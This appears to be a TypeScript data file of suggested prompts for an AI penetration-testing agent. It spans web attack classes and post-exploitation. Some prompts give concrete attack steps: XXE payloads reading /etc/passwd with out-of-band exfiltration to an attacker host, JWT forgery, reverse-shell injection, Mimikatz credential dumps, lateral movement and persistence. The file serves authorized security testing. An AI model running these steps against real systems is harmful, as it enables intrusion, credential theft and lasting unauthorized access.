          { label: 'Change while confirming', prompt: 'Check whether changing my e-mail address while a confirmation runs marks the wrong address as verified. I will give you two mailboxes.' },
          { label: 'Used credit comes back', prompt: 'Find out whether saving my profile at the same moment as using one unit of my free quota gives the unit back.' },
          { label: 'Which limits could be raced?', prompt: 'Read the captured traffic and list the limits, single-use codes and balances where two simultaneous requests could both pass. Do not test them yet.' },
        ],
      },
    ],
  },
  {
    id: 'business_logic',
    title: 'Business Logic',
    items: [
      {
        suggestions: [
          { label: 'Does the shop trust my price?', prompt: 'Check whether the shop trusts a price, discount or shipping cost sent by the browser. Stop before the order and put the cart back.' },
          { label: 'Negative and odd quantities', prompt: 'With my test account, check negative, zero and fractional quantities in the cart and tell me what the checkout total says.' },
          { label: 'Coupons used twice', prompt: 'Check whether my test coupon can be applied twice or combined with the other one. Ask me for the codes.' },
          { label: 'Paid features for free', prompt: 'Read the app\'s JavaScript, find the features locked behind the paid plan, and check whether the server really refuses them to my free account.' },
          { label: 'Can payment be skipped?', prompt: 'Find out whether an order can become paid without a payment. Tell me what you can prove without placing an order.' },
          { label: 'Rate limit bypass', prompt: 'Check whether the limit on the search API can be bypassed with a header or another spelling of the path.' },
        ],
      },
    ],
  },
  {
    id: 'api_protocol_attacks',
    title: 'API Protocol Attacks',
    items: [
      {
        suggestions: [
          { label: 'Ways to a private field', prompt: 'Read the GraphQL schema and show every way to a field that sounds private' },
          { label: 'One user reads another\'s data', prompt: 'Check with my two test accounts whether one can read the other\'s e-mail through GraphQL' },
          { label: 'Mutations for administrators', prompt: 'Which GraphQL mutations can an ordinary user run that only administrators should? Change nothing' },
          { label: 'gRPC against its JSON paths', prompt: 'Compare the gRPC service with its JSON paths: does one of them skip the login?' },
          { label: 'Webhook signature and repeat', prompt: 'Is the signature of the repository webhook checked, and can an old delivery be sent again?' },
          { label: 'Data from other services', prompt: 'Which data does the app take over from other services, and does it clean it?' },
        ],
      },
    ],
  },
  {
    id: 'parser_differential',
    title: 'Parser Differentials',
    items: [
      {
        suggestions: [
          { label: 'Two readers of one request', prompt: 'The gateway checks the plan and the application behind it builds the preview. Do both read the same request alike?' },
          { label: 'A field sent twice', prompt: 'Can a field that is sent twice get a locked report past the check?' },
          { label: 'Body against address', prompt: 'Does the same field in the address and in the body pass the plan check?' },
          { label: 'A locked word in other letters', prompt: 'Can a visitor open a locked topic by writing its name in fullwidth letters?' },
          { label: 'Names that look alike', prompt: 'Does our sign-up take a name with lookalike letters for a new name? Do not create accounts' },
        ],
      },
    ],
  },
  {
    id: 'access_control',
    title: 'Broken Access Control',
    items: [
      {
        suggestions: [
          { label: 'Bypass a 401/403 on a restricted path', prompt: 'For the endpoint returning 401/403, capture a baseline (status, length, body hash) with execute_curl, then sweep the bypass matrix against BOTH the directory and the concrete resource behind it: full HTTP method/verb space (standard + WebDAV + randomized-case + a non-standard token), method-override headers (X-HTTP-Method-Override), and path normalization (trailing slash, trailing dot, //, /./, /..;/, %2e, %2f, double-encoding). Report any mutation that returns the protected content.' },
          { label: 'Trust-header bypass (X-Original-URL etc.)', prompt: 'Test reverse-proxy trust-header bypass on the blocked path. First send X-Original-URL / X-Rewrite-URL pointing at a definitely-invalid path and confirm the back-end returns its OWN 404 (proving it honors the header); then swap to the restricted path. Also sweep X-Forwarded-For, X-Real-IP, X-Custom-IP-Authorization, X-Forwarded-Host, and Referer, diffing each against the baseline.' },
          { label: 'Hunt IDOR / BOLA with a two-account differential', prompt: 'Map every user-controllable object reference (numeric id, UUID, filename, token) in URLs, params, and JSON bodies. Using two accounts if available, request objects owned by User B while authenticated as User A across read/create/update/delete/export routes and diff responses; a 200 returning data owned by another principal confirms IDOR. Enumerate predictable ids with execute_ffuf (decimal/hex/timestamp) and script the two-session diff with execute_code.' },
          { label: 'Forced browsing to hidden admin functions', prompt: 'Enumerate privileged/admin endpoints with execute_ffuf against SecLists Discovery/Web-Content wordlists, diffing status/length against a known-denied baseline; mine client JS with execute_jsluice and render with execute_playwright to surface endpoints the UI hides. Then call each privileged function as a low/no-privilege principal and diff to confirm missing function-level authorization.' },
          { label: 'Tamper client-side role / hidden fields', prompt: 'Run execute_arjun to discover hidden parameters (role, isAdmin, uid, debug), then use execute_curl to flip role/flag/level values in query strings, cookies, hidden form fields, and JSON bodies and diff the response toward privileged access. Test mass assignment by adding fields the API did not send you (role, owner, isVerified) to update/create bodies.' },
          { label: 'Attack a JWT / session token', prompt: 'Decode the session/JWT with execute_code and inspect role/identity claims. Test alg:none (unsigned, signature stripped, plus mixed-case obfuscation), attempt an offline weak-secret crack with jwt_tool or hashcat mode 16500 via kali_shell, test RS->HS key confusion and kid handling, then forge a privileged claim and diff the authorized response. For plain role cookies, tamper the value directly.' },
          { label: 'Confirm the route exposure leads recon found', prompt: 'Query the graph for pending Route Exposure leads: Vulnerability nodes with source route_exposure, needs_agent_confirmation true and exposure_kind anonymous_access or sensitive_data. For each, request the route without credentials (GET, HEAD or OPTIONS only), compare it with the logged-in answer where a profile exists, and decide whether it serves data that should need a login. Confirm the real ones with their exact finding id; list the public-by-design ones as rejected with the reason.' },
          { label: 'Check whose data the exposed export returns', prompt: 'Query the graph for Route Exposure leads: Vulnerability nodes with source route_exposure and exposure_kind sensitive_data whose route_class is data_export or whose pii_types is not empty. Request each one anonymously and, where a profile exists, logged in, writing both bodies to files with execute_curl. Read them with one execute_code script that prints only the record counts, the key names and whether the records belong to the logged-in user, never a value. Records of other users served to anyone confirm the lead; record it with its exact finding id.' },
        ],
      },
    ],
  },
  {
    id: 'federated_identity',
    title: 'OAuth / OIDC / SAML',
    items: [
      {
        suggestions: [
          { label: 'Map the sign-in flow', prompt: 'Find every sign-in that goes through an identity provider. Read captured traffic and the discovery document or SAML metadata, complete the normal sign-in with the test account I give you, and tell me which checks apply. Change nothing yet.' },
          { label: 'Check redirect_uri validation', prompt: 'Test which redirect_uri values the authorization server accepts for this client. Use a host under .invalid, read the Location header, and never follow it.' },
          { label: 'Look for a leaked authorization code', prompt: 'Check whether the authorization code can leave the callback page, through an open redirect on the app or through the Referer header, and whether it is still usable when it does.' },
          { label: 'Accepts a token of another app?', prompt: 'Check whether the login endpoint accepts an id_token or access token that the same identity provider issued to a different client. Ask me for the client and the test account you need.' },
          { label: 'SAML signature wrapping', prompt: 'Test the SAML login for signature wrapping with a harmless marker in the display name, and show the control that was refused.' },
          { label: 'Is the sign-in bound to the browser?', prompt: 'Check whether the OAuth callback works in a browser that never started the sign-in, which would allow login CSRF.' },
        ],
      },
    ],
  },
  {
    id: 'account_takeover',
    title: 'Account Takeover',
    items: [
      {
        suggestions: [
          { label: 'Map the ways in', prompt: 'List every way to sign in to this app or recover an account: web, API, mobile, provider sign-in, magic link, reset, recovery codes. Complete the normal sign-in with the test account I give you and tell me which checks apply. Change nothing yet.' },
          { label: 'Can the second factor be skipped?', prompt: 'With my test account, check whether any page or API answers after the password but before the code. Compare it with no session and with a full session.' },
          { label: 'Are reset links predictable?', prompt: 'Request up to five password resets for my test account, ask me for the links, and check whether you can predict the next token before I read the mail.' },
          { label: 'Can the reset link be poisoned?', prompt: 'Check whether a request header can change the host of the reset link mailed to my test account. Use a host under .invalid and never open the link.' },
          { label: 'Accounts merged by e-mail?', prompt: 'Check what happens when I sign in through the identity provider with the same e-mail address as my password account. Ask me for the identities you need.' },
          { label: 'Is there a limit on wrong codes?', prompt: 'Check whether this app limits wrong one-time codes on my test account. If the Rules of Engagement do not allow account lockout, tell me what you could not test.' },
        ],
      },
    ],
  },
  {
    id: 'web_cache_poisoning',
    title: 'Web Cache Poisoning',
    items: [
      {
        suggestions: [
          { label: 'What comes from a cache', prompt: 'Which pages of the target come from a shared cache, and which parts of a request are in its key?' },
          { label: 'Can an outsider change it?', prompt: 'Can an outsider change what other visitors get from the cache? Use only addresses of your own' },
          { label: 'Confirm recon\'s cache findings', prompt: 'Confirm the cache findings of the recon scan on addresses that nobody else opens' },
          { label: 'The framework\'s own page store', prompt: 'Does the framework keep finished pages itself, and does a header end up in them?' },
          { label: 'A private page in the cache', prompt: 'Can the page of my test account land in the cache under an address that ends in .css?' },
          { label: 'What could not be tested', prompt: 'Which cache problems could not be tested safely here, and why?' },
        ],
      },
    ],
  },
  {
    id: 'http_request_smuggling',
    title: 'HTTP Request Smuggling / Desync',
    items: [
      {
        suggestions: [
          { label: 'Confirm a front/back-end chain exists', prompt: 'Query the graph for HTTP endpoints and their response headers. Identify whether a reverse proxy / load balancer / CDN / cache sits in front of a distinct back-end (Via, X-Cache, CF-Ray, X-Served-By, differing Server / X-* headers, or a front tier that answers some paths itself). Only pursue smuggling on a confirmed multi-tier path; report the evidence for the chain.' },
          { label: 'Detect a CL.TE / TE.CL desync with raw sockets', prompt: 'On the confirmed fronted endpoint, use execute_code with a raw socket (byte-exact framing over ONE keep-alive connection, unique filename per run) to send CL.TE and TE.CL probes: a chunked body ended early with a Content-Length that hides trailing bytes, and its inverse. Use timing only as a screening signal. Do NOT declare it safe on a clean timing probe.' },
          { label: 'Fuzz obfuscated Transfer-Encoding (TE.TE)', prompt: 'Use execute_code raw sockets to systematically vary the Transfer-Encoding header one byte at a time (xchunked, leading space/tab, duplicated TE header, odd casing, trailing whitespace, embedded CR/LF) and diff status / timing / connection-close against a captured baseline. A single-byte mutation that one tier honours and the other ignores is the desync candidate.' },
          { label: 'Prove the desync across a SEPARATE connection', prompt: 'For a candidate desync, rule out the HTTP pipelining false positive: with execute_code, issue the poisoning request on one socket, then a NORMAL request on a DIFFERENT fresh connection, and confirm the smuggled prefix visibly changed that separate-connection response. An effect that only appears within one reused connection is pipelining, not a desync -- do not report it.' },
          { label: 'Weaponize via routing metadata (Host / authority)', prompt: 'Once a desync is confirmed on a separate connection, smuggle a request whose method/path targets a front-blocked or internal-only resource, and systematically vary the smuggled request Host / authority to reach internal virtual hosts the front tier normally rewrites. Follow with a normal request on the same connection to read the smuggled response and cite the exact framing variant that proved impact.' },
        ],
      },
    ],
  },
  {
    id: 'xxe',
    title: 'XML External Entity (XXE)',
    items: [
      {
        suggestions: [
          { label: 'Find and probe the XML attack surface', prompt: 'Enumerate every endpoint that parses XML: SOAP / XML-RPC / REST-that-takes-XML, any .wsdl or ?wsdl artifact, and file uploads that accept SVG / DOCX / XLSX / SAML. With execute_curl, POST a minimal well-formed XML document (Content-Type: application/xml) to each candidate and read the response and error text to confirm which endpoint parses XML and which element names it expects. Authenticate first if the endpoint sits behind a login.' },
          { label: 'Confirm entity processing then read a file (in-band)', prompt: 'On the XML-parsing endpoint, first send a CONTROL internal entity (<!DOCTYPE r [ <!ENTITY probe "MARKER"> ]><r><field>&probe;</field></r>) and diff the response to prove entity substitution is on. Then swap to an external SYSTEM entity pointing at file:///etc/hostname referenced in a reflected field; once proven, enumerate and read the objective file. Build the bodies with execute_code so the & and % characters survive.' },
          { label: 'Blind XXE: out-of-band exfiltration via external DTD', prompt: 'When nothing is reflected, stand up a listener (interactsh, or python3 -m http.server on kali via job_spawn), then send a client body referencing your external DTD (<!DOCTYPE r SYSTEM "http://YOUR-HOST/oob.dtd">) whose DTD defines a parameter entity that reads file:///etc/passwd and appends it to a callback URL. Read the exfiltrated data from your listener log; wrap the source in php://filter base64 or use an ftp:// callback for multi-line files.' },
          { label: 'Error-based XXE via a local system DTD (no egress)', prompt: 'If the target cannot reach your callback, use error-based exfiltration through an on-target DTD: reference file:///usr/share/xml/fontconfig/fonts.dtd, redefine a parameter entity to embed file:///etc/passwd into a nonexistent-file path, and read the file contents from the resulting parse-error message. Craft the nested parameter-entity payload with execute_code and send via execute_curl.' },
          { label: 'Deliver XXE by switching content-type or via XInclude', prompt: 'If the endpoint takes JSON or form data, re-send the request with Content-Type: application/xml and an equivalent XML body carrying the DOCTYPE + external entity. If the DOCTYPE is stripped but you control a value inside server-composed XML, use XInclude instead: <r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></r>.' },
          { label: 'XXE via file upload (SVG / OOXML) and SSRF via entities', prompt: 'For an upload that accepts SVG, embed a DOCTYPE with an external entity and reference it in a <text> element (works when the app rasterizes or echoes the SVG). For DOCX/XLSX, unzip with kali_shell (7z x), inject an external-DTD OOB payload into word/document.xml or xl/workbook.xml, rezip and upload. To pivot to SSRF, point the entity at http://169.254.169.254/latest/meta-data/ or an internal service and read the reflected or exfiltrated response.' },
        ],
      },
    ],
  },
  {
    id: 'crypto_attack',
    title: 'Cryptographic Attacks',
    items: [
      {
        suggestions: [
          { label: 'Inventory and fingerprint crypto tokens', prompt: 'Enumerate every attacker-controllable value the server decrypts or verifies (session/auth/remember cookies, hidden fields, token/sig/state params, Authorization headers). With execute_code, url-decode then base64/hex-decode each, record the raw byte length, and check whether it changes per issue. Fingerprint the construction: length a multiple of 8/16 (block cipher / CBC with prepended IV), repeating 16-byte blocks (ECB), three dot-separated parts (JWT), a fixed-length trailer (keyed MAC/HMAC), or an n/e/c triple (RSA).' },
          { label: 'Detect and run a CBC padding oracle', prompt: 'Resend the ciphertext token with single bytes flipped (last byte of the last block, and IV bytes) and classify responses into buckets: padding/format error vs content/authz rejected vs accepted, comparing status, body, length and timing. If the padding-error bucket is distinguishable, script a CBC padding-oracle attack in execute_code (requests loop, no padbuster available) to DECRYPT the token block-by-block, then run it in reverse to FORGE a ciphertext that decrypts to a value that passes the check.' },
          { label: 'CBC bit-flip / ECB cut-and-paste (no key)', prompt: 'If the token is unauthenticated CBC, use bit-flipping: to change plaintext byte j of block i, XOR byte j of the preceding ciphertext block (or the IV for block 0) by known_pt ^ desired_pt, targeting a block whose corruption the app ignores. If it is ECB, probe by encrypting a long run of one character to find repeated blocks, then cut-and-paste equal-size blocks (or do byte-at-a-time recovery of an appended secret). Script the byte math with execute_code + pwntools.' },
          { label: 'Attack a JWT (alg:none / confusion / weak secret)', prompt: 'Decode the JWT header and payload. Try alg:none with the signature stripped; if HS*, crack the secret offline with hashcat -m 16500 or jwt_tool -C -d wordlist and re-sign forged claims; if RS256, fetch the public key (/.well-known/jwks.json or a cert endpoint) and forge an HS256 token signed with the public-key bytes as the HMAC secret (algorithm confusion). Also test kid path/injection, jwk, and jku header injection with jwt_tool.' },
          { label: 'Hash length extension on H(secret||message)', prompt: 'If a signature is MAC = H(secret || message) with a Merkle-Damgard hash (MD5/SHA1/SHA256) rather than HMAC (recognise by digest length), forge a valid MAC for message||padding||appended-data without the secret: brute-force the secret length and script the Merkle-Damgard state-restore in execute_code (hashpump is not installed; pip install hashpumpy if the sandbox has network). The classic sink is a signed URL/query string like ?...&mac=.' },
          { label: 'Keystream reuse, RSA, and predictable tokens', prompt: 'For stream/CTR/GCM ciphertexts, test nonce/keystream reuse: XOR two ciphertexts from the same key+nonce to cancel the keystream (two-time pad) and crib-drag or recover the keystream from a known plaintext. For RSA n/e/c, try small-e cube root, gcd of two moduli (shared prime), Fermat (close primes), and Wiener (small d) with Crypto.Util.number, querying factordb.com via requests. For generated tokens (session ids, reset tokens, OTPs), collect several samples and test LCG/Mersenne-Twister/time-seed predictability before assuming strong crypto. Always rule out classical ciphers and layered base64/hex/XOR encodings first.' },
        ],
      },
    ],
  },
  {
    id: 'llm_application_attack',
    title: 'AI Feature Attacks',
    items: [
      {
        suggestions: [
          { label: 'Find the AI feature', prompt: 'Find the chat and assistant endpoints of the target and list the functions they can call' },
          { label: 'A record of another customer', prompt: 'Check whether the assistant shows my first test account a record of my second one' },
          { label: 'Documents of another customer', prompt: 'Test whether the document search answers with files of another customer' },
          { label: 'Code in the chart assistant', prompt: 'Check whether the chart assistant runs code that I choose, and stop at a hash' },
          { label: 'Which scanner findings are real?', prompt: 'Work through the AI Gauntlet findings: which of them has a real effect?' },
          { label: 'Can the model be copied?', prompt: 'Can the price assistant be copied with 18 questions?' },
        ],
      },
    ],
  },
  {
    id: 'cloud_iam',
    title: 'Cloud IAM',
    items: [
      {
        suggestions: [
          { label: 'Who does this key belong to?', prompt: 'Who does the cloud key in uploads/ belong to, and in which account? Our account is <account id>' },
          { label: 'What may this identity do?', prompt: 'What may the identity in uploads/ do in our account <account id>? Ask for its rights only, change nothing' },
          { label: 'Can it become a stronger one?', prompt: 'Could the identity in uploads/ become a stronger identity in our account <account id>? Show the right, the policy that gives it, and what stands in the way' },
          { label: 'Does the limit hold?', prompt: 'Does the permissions boundary or the condition on the identity in uploads/ really hold in our account <account id>?' },
          { label: 'Which rights are too much?', prompt: 'Which rights of the service account in uploads/ are not needed for its job in our project <project id>?' },
          { label: 'What will the owner see?', prompt: 'What will the owner of the cloud account see in the log when you check this key?' },
        ],
      },
    ],
  },
  {
    id: 'manual_exploit',
    title: 'Manual Exploitation',
    items: [
      {
        suggestions: [
          { label: 'Nuclei-verified exploit execution', prompt: 'Query the graph for Nuclei-confirmed vulnerabilities. For the most critical one, use execute_curl or execute_code to manually craft and send the exploit payload. Confirm exploitation and demonstrate impact.' },
          { label: 'Custom exploit script from PoC', prompt: 'Query the graph for the most critical CVE, then use web_search to find a public exploit PoC. Adapt it using execute_code (Python) to work against the target, execute it, and confirm exploitation.' },
          { label: 'Reverse shell via curl exploitation', prompt: 'Identify a confirmed RCE vulnerability on a web target. Use execute_curl to manually exploit it and inject a reverse shell payload (bash, python, or netcat). Set up the listener in kali_shell.' },
          { label: 'Exploit misconfigured service', prompt: 'Query the graph for services with known misconfigurations (unauthenticated Redis, open MongoDB, exposed Docker API, Kubernetes dashboard). Use kali_shell tools to exploit the misconfiguration and gain access.' },
          { label: 'Exploit exposed management interface', prompt: 'Query the graph for management interfaces (Tomcat Manager, Jenkins, JMX, phpMyAdmin). Attempt access using discovered or default credentials, then leverage the interface to deploy a payload or execute commands.' },
        ],
      },
    ],
  },
]

// =============================================================================
// POST-EXPLOITATION SUGGESTION DATA
// =============================================================================

export const POST_EXPLOITATION_GROUPS: SESubGroup[] = [
  {
    id: 'cred_harvest',
    title: 'Credential Harvesting & Cracking',
    items: [
      {
        suggestions: [
          { label: 'Hunt for secrets and credentials', prompt: 'Search the compromised server for passwords, API keys, tokens, and secrets in config files, environment variables, .env files, .bash_history, application configs, and web server configs. Report all findings.' },
          { label: 'Dump and crack password hashes', prompt: 'Extract password hashes from /etc/shadow (Linux) or SAM database (Windows via Meterpreter hashdump). Use kali_shell with john or hashcat to crack the hashes with common wordlists.' },
          { label: 'Database credential extraction', prompt: 'Search for database connection strings and credentials in web application config files (wp-config.php, .env, settings.py, application.properties, web.config). Connect to found databases and dump user/credential tables.' },
          { label: 'Extract private keys and certificates', prompt: 'Search the filesystem for SSH private keys (~/.ssh/id_rsa, /etc/ssh/), TLS private keys, PFX/P12 files, and PGP keys. Test each key for passwordless access to other systems.' },
          { label: 'Browser and application credential dump', prompt: 'Search for saved credentials in browser profiles, password managers, FTP client configs (FileZilla), email client configs, and application credential stores. Extract and organize all found credentials.' },
        ],
      },
    ],
  },
  {
    id: 'privesc',
    title: 'Privilege Escalation',
    items: [
      {
        osLabel: 'Linux',
        suggestions: [
          { label: 'SUID/SGID binary exploitation', prompt: 'Run find / -perm -4000 2>/dev/null to list all SUID binaries. Cross-reference with GTFOBins using web_search to find exploitable binaries. Attempt privilege escalation via the most promising vector.' },
          { label: 'Sudo misconfiguration exploitation', prompt: 'Run sudo -l to check sudo permissions. Identify any NOPASSWD entries, wildcard abuse, or LD_PRELOAD/LD_LIBRARY_PATH exploitation paths. Use GTFOBins to escalate to root.' },
          { label: 'Writable cron job exploitation', prompt: 'Enumerate all cron jobs (crontab -l, /etc/crontab, /etc/cron.d/*, /var/spool/cron/). Find any writable scripts executed by root. Inject a reverse shell or add a backdoor user to escalate privileges.' },
          { label: 'Linux kernel exploit check', prompt: 'Collect kernel version (uname -a), distribution info, and installed packages. Use web_search to find applicable kernel exploits (DirtyPipe, DirtyCow, etc.). Compile and run the most suitable exploit via execute_code.' },
          { label: 'Capability-based escalation', prompt: 'Run getcap -r / 2>/dev/null to find binaries with special capabilities. Check for cap_setuid, cap_dac_read_search, cap_net_raw, or cap_sys_admin. Exploit the capabilities to escalate to root.' },
        ],
      },
      {
        osLabel: 'Windows',
        suggestions: [
          { label: 'Windows service misconfiguration', prompt: 'Use Meterpreter getsystem and check for unquoted service paths, writable service binaries, and modifiable service configurations. Exploit the most promising vector to escalate to SYSTEM.' },
          { label: 'Token impersonation (Potato attacks)', prompt: 'Check current privileges with whoami /priv. If SeImpersonatePrivilege is enabled, use a Potato attack (JuicyPotato, PrintSpoofer, GodPotato) via metasploit_console to escalate to SYSTEM.' },
          { label: 'Credential harvesting with Mimikatz', prompt: 'Load Mimikatz via Meterpreter (load kiwi) and run creds_all to dump plaintext passwords, NTLM hashes, and Kerberos tickets from memory. Report all harvested credentials.' },
        ],
      },
    ],
  },
  {
    id: 'lateral_movement',
    title: 'Lateral Movement',
    items: [
      {
        suggestions: [
          { label: 'Map internal network and pivot', prompt: 'Enumerate network interfaces (ifconfig/ipconfig), ARP tables (arp -a), routing tables, and /etc/hosts. Discover internal hosts and subnets, then set up Meterpreter autoroute to pivot into the internal network.' },
          { label: 'Harvest SSH keys and move laterally', prompt: 'Collect all SSH keys (~/.ssh/), known_hosts, authorized_keys, and bash_history SSH commands. Attempt to SSH into discovered internal hosts using the harvested keys and any cracked credentials.' },
          { label: 'Port forwarding for internal access', prompt: 'Set up Meterpreter port forwarding (portfwd add) to access internal services that are not directly reachable. Forward interesting internal ports (web admin panels, databases, RDP) to the attacker machine.' },
          { label: 'Internal service enumeration', prompt: 'From the compromised host, use kali_shell to scan the internal network (nmap or naabu) for additional hosts and services. Identify high-value targets like domain controllers, databases, file servers, and CI/CD systems.' },
          { label: 'SMB/WinRM lateral movement', prompt: 'Use discovered credentials to attempt lateral movement via SMB (psexec, smbexec) or WinRM to other Windows hosts. Use metasploit_console modules like exploit/windows/smb/psexec.' },
        ],
      },
    ],
  },
  {
    id: 'data_exfil',
    title: 'Data Access Verification',
    items: [
      {
        suggestions: [
          { label: 'Verify database access and enumerate data', prompt: 'Find database credentials in application config files. Connect to the database (MySQL, PostgreSQL, MongoDB) and enumerate all databases, tables, and verify access to sensitive data (users, credentials, PII, financial records). Document the scope of accessible data.' },
          { label: 'Source code and configuration exposure assessment', prompt: 'Search for application source code repositories (.git directories), deployment scripts, CI/CD configs, Dockerfiles, and Kubernetes manifests. Analyze for hardcoded secrets and document the exposure.' },
          { label: 'Backup file discovery', prompt: 'Search for backup files: *.bak, *.sql, *.dump, *.tar.gz, *.zip in common backup locations (/backup, /var/backups, /tmp, /opt, home directories). Assess and document what sensitive data is accessible via unprotected backups.' },
          { label: 'Email and document exposure assessment', prompt: 'Search for emails (Maildir, mbox), documents (*.pdf, *.docx, *.xlsx), and spreadsheets containing sensitive information. Look in home directories, /var/mail, and application data directories. Document the scope of accessible data.' },
          { label: 'Cloud credential exposure assessment', prompt: 'Search for cloud provider credentials: AWS (~/.aws/credentials), GCP (service account JSON), Azure (azure.json), and Kubernetes configs (~/.kube/config). Test validity and document accessible cloud resources.' },
        ],
      },
    ],
  },
  {
    id: 'persistence',
    title: 'Persistence Risk Assessment',
    items: [
      {
        osLabel: 'Linux',
        suggestions: [
          { label: 'Test cron job persistence vector', prompt: 'Assess whether the compromised access allows adding a cron job that would survive reboots. Add a benign test entry to crontab and verify it persists. Document the persistence risk for remediation recommendations.' },
          { label: 'Test SSH key injection vector', prompt: 'Assess whether the compromised access allows injecting an SSH public key into authorized_keys files. Generate a test key pair, inject it, and verify passwordless SSH access. Document the persistence risk.' },
          { label: 'Test unauthorized account creation', prompt: 'Assess whether the compromised access allows creating new user accounts with elevated privileges. Attempt to create a test account and verify access. Document the persistence risk for remediation.' },
          { label: 'Test systemd service persistence vector', prompt: 'Assess whether the compromised access allows creating a systemd service that executes on boot. Write a benign test service, enable it, and verify it starts on restart. Document the persistence risk.' },
        ],
      },
      {
        osLabel: 'Windows',
        suggestions: [
          { label: 'Test registry run key persistence', prompt: 'Assess whether the compromised access allows adding a registry run key (HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run) for persistence. Add a benign test entry and verify it executes on login. Document the risk.' },
          { label: 'Test scheduled task persistence', prompt: 'Assess whether the compromised access allows creating scheduled tasks for persistence. Create a benign test task and verify execution on startup. Document the persistence risk for remediation.' },
          { label: 'Test Meterpreter persistence mechanism', prompt: 'Use Meterpreter persistence module to assess whether the system is vulnerable to auto-starting payload persistence. Document the persistence vector and recommend mitigations.' },
        ],
      },
    ],
  },
  {
    id: 'sys_enum',
    title: 'System & Environment Enumeration',
    items: [
      {
        suggestions: [
          { label: 'Full system enumeration', prompt: 'Collect comprehensive system information: OS version, kernel, hostname, architecture, installed packages, running processes, logged-in users, environment variables, mounted filesystems, and scheduled tasks.' },
          { label: 'User and group enumeration', prompt: 'Enumerate all user accounts (/etc/passwd, net user), groups (/etc/group), sudo permissions, login history (lastlog, wtmp), and currently logged-in users. Identify service accounts and privileged users.' },
          { label: 'Network configuration mapping', prompt: 'Map all network interfaces, IP addresses, routing tables, DNS configuration, active connections (netstat/ss), listening services, firewall rules (iptables/ufw), and ARP neighbors.' },
          { label: 'Process and service audit', prompt: 'List all running processes with their owners and command lines (ps aux). Identify services running as root, unusual processes, and processes with network connections. Check for Docker/container environments.' },
          { label: 'Installed software and patch level', prompt: 'List all installed packages and their versions (dpkg -l, rpm -qa, pip list, npm list -g). Identify security patches applied and missing. Flag any software with known privilege escalation vulnerabilities.' },
          { label: 'Proof of access (web server)', prompt: 'Locate the web server document root and place a proof-of-access file (e.g., pentest-proof.txt) demonstrating write access was achieved. Take a screenshot via execute_curl to document the result for the engagement report.' },
        ],
      },
    ],
  },
]
